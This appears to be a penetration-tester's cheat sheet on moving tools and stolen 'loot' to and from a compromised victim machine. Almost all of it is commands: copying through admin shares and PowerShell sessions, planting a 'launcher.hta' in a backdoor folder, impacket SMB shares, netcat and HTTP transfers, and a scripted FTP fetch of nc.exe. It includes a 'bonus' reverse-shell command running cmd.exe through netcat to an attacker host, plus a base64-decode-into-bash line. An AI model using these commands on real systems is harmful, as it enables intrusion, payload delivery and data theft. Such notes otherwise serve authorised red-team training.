# Transfer files

You can (should?) usually run your tools through a Socks proxy in the victim's machine.

However, a Socks proxy is not always available or feasible; you may need to transfer files, tools or even loot.

# Got access to Admin share c$

```
# Windows to windows: SMB
net use \\192.168.1.48
cp .\hist \\192.168.1.48\c$\hax\hist2.txt
[System.IO.File]::Copy("hist", "\\192.168.1.48\c$\hax\hist.txt", $True)

#### Windows to windows: SMB
$sess = new-pssession -computer dc0
Copy-Item "c:\local.exe" -Destination "C:\Users\Public" -ToSession $sess

#### Linux to windows: SMB
smbclient //192.168.1.48/c$ -c "mkdir \\temp\\backdoor; cd \\temp\\backdoor; prompt ;lcd /tmp; put launcher.hta; exit"
```

# No admin required

```
#### Windows to linux: SMB
impacket-smbserver secure .
copy \\$LHOST\secure\nc64.exe .

#### Windows to linux: SMB v2
impacket-smbserver secure . -smb2support

# Bonus: spawn shell straight from share
\\$LHOST\secure\nc64.exe $LHOST $LPORT -e cmd.exe

#### Linux web server: 80
python3 -m http.server 80

#### Base64 between PCs
cat $FILENAME | base64 # copy output
echo -n "$BASE64FILE" | base64 -d | bash # run the file in bash

#### Linux to linux: netcat
nc -lvnp 443 < $FILENAME
nc $LHOST 443 > $FILENAME
```

# FTP in non-interactive shell

```
C:\Users\someone>echo open 10.10.4.4 21> ftp.txt
C:\Users\someone>echo USER someone>> ftp.txt
C:\Users\someone>echo lab>> ftp.txt
C:\Users\someone>echo bin >> ftp.txt
C:\Users\someone>echo GET nc.exe >> ftp.txt
C:\Users\someone>echo bye >> ftp.txt

# Initiate FTP
ftp -v -n -s:ftp.txt
```

# Tips

Merge together .NET assemblies using ILMerge (<https://github.com/dotnet/ILMerge>) and just transfer a single file.

```

```